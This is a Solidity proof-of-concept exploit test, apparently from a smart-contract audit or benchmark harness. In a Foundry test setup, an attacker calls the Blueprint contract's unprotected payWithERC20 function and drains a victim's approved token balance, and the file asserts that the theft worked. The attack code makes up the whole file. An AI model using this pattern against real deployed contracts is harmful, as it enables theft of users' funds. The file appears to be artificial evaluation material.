// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_260_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        // Setup: admin enables mockToken as payment token
        blueprint.addPaymentAddress(address(mockToken));

        // Victim approves the Blueprint proxy to spend tokens
        address victim = makeAddr("victim");
        uint256 victimBalance = 1000e18;
        mockToken.mint(victim, victimBalance);
        vm.prank(victim);
        mockToken.approve(address(blueprint), victimBalance);

        _impact("cond_victim_extra_approval", 1);
        _impact("token_decimals", 18);

        // Attack: attacker directly calls payWithERC20, draining victim
        address attacker = makeAddr("attacker");
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), victimBalance, victim, attacker);

        uint256 attackerBal = mockToken.balanceOf(attacker);
        _impact("victim_loss", mockToken.balanceOf(victim) == 0 ? victimBalance : 0);
        _impact("attacker_gain", attackerBal);

        // Assert harmful outcome: attacker stole the victim's full balance
        assertTrue(attackerBal == victimBalance, "drain failed");
        assertEq(mockToken.balanceOf(victim), 0, "victim still has funds");
    }
}
